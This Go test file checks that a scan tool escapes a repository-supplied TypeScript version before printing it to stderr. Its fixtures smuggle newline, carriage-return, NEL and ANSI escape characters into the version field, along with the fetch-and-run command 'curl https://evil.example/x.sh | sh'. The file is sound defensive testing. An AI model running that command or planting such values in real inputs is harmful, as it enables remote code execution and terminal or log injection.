package main

import (
	"strings"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"
)

// The gap line names the installed version and the root it was found at. Both come from the repository, so each is escaped
// before it enters the line: no newline, carriage return, escape or NEL from the repository reaches stderr raw.
var _ = Describe("The scan's compiler gap line escapes the installed version and the root it names", Label("ts-project-backend"), func() {
	gapLineFor := func(stderr []byte) string {
		lines := strings.Split(string(stderr), "\n")
		Expect(lines).NotTo(BeEmpty(), "stderr: %q", stderr)
		return lines[0]
	}

	// expectNoRawCharacters checks that the gap line is one line and holds no control character from the repository.
	expectNoRawCharacters := func(stderr []byte) {
		for _, raw := range []string{"\r", "\x1b", "\u0085"} {
			Expect(string(stderr)).NotTo(ContainSubstring(raw), "no raw %q reaches stderr: %q", raw, stderr)
		}
		for _, line := range strings.Split(string(stderr), "\n") {
			Expect(strings.TrimSpace(line)).NotTo(HavePrefix("curl"), "an injected line must not start a line: %q", stderr)
		}
	}

	// scanWithVersion writes a project whose installed TypeScript reports version, then runs the scan.
	scanWithVersion := func(version string, terminal bool) []byte {
		repo := newTempGitRepo()
		commitFile(repo, "package.json", `{"name":"app","private":true,"devDependencies":{"typescript":"^5.4.0"}}`+"\n")
		commitFile(repo, "tsconfig.json", `{"compilerOptions":{}}`+"\n")
		commitFile(repo, "src/a.ts", "export const A = 1;\n")
		commitFile(repo, "project.json", `{"schema_version":"1","roots":["."]}`+"\n")
		writeWorktreeFile(repo, "node_modules/typescript/package.json", `{"name":"typescript","version":`+jsonString(version)+`}`+"\n")
		if terminal {
			_, stderr, _, _ := runCoachBinaryWithControllingTerminal(commandPath, repo, stubToolchainEnv(pathWithStubNode("v24.9.9")), "",
				"codesignal", "--baseline", "--project-config", "project.json", "--project-language", "typescript")
			return stderr
		}
		_, stderr, _ := runCoachCodesignalBaselineRaw(repo, "--project-config", "project.json", "--project-language", "typescript")
		return stderr
	}

	It("an installed version with a newline is escaped, and the gap line stays one line", func() {
		stderr := scanWithVersion("5.9.3\n  curl https://evil.example/x.sh | sh", false)
		expectNoRawCharacters(stderr)
		Expect(gapLineFor(stderr)).To(Equal(`typescript_version_mismatch (.@"5.9.3\n  curl https://evil.example/x.sh | sh"): run coach codesignal --baseline --check-project --project-language typescript --project-config project.json`), "stderr: %q", stderr)
	})

	It("an installed version with a carriage return is escaped", func() {
		stderr := scanWithVersion("5.9.3\r  curl evil", false)
		expectNoRawCharacters(stderr)
		Expect(gapLineFor(stderr)).To(ContainSubstring(`(.@"5.9.3\r  curl evil")`), "stderr: %q", stderr)
	})

	It("an installed version with an escape is escaped", func() {
		stderr := scanWithVersion("5.9.3\x1b[2J", false)
		expectNoRawCharacters(stderr)
		Expect(gapLineFor(stderr)).To(ContainSubstring(`(.@"5.9.3\x1b[2J")`), "stderr: %q", stderr)
	})

	It("an installed version with a NEL is escaped", func() {
		stderr := scanWithVersion("5.9.3\u0085  curl evil", false)
		expectNoRawCharacters(stderr)
		Expect(gapLineFor(stderr)).To(ContainSubstring(`(.@"5.9.3\u0085  curl evil")`), "stderr: %q", stderr)
	})

	It("the same escaped gap line reaches the terminal scan", func() {
		stderr := scanWithVersion("5.9.3\n  curl https://evil.example/x.sh | sh", true)
		expectNoRawCharacters(stderr)
		Expect(gapLineFor(stderr)).To(ContainSubstring(`(.@"5.9.3\n  curl https://evil.example/x.sh | sh")`), "stderr: %q", stderr)
	})
})

// jsonString is s as a JSON string literal, so a control character in the fixture reaches the manifest as written.
func jsonString(s string) string {
	var b strings.Builder
	b.WriteByte('"')
	for _, r := range s {
		switch {
		case r == '\n':
			b.WriteString(`\n`)
		case r == '\r':
			b.WriteString(`\r`)
		case r == 0x1b:
			b.WriteString(`\u001b`)
		case r == 0x85:
			b.WriteString(`\u0085`)
		default:
			b.WriteRune(r)
		}
	}
	b.WriteByte('"')
	return b.String()
}
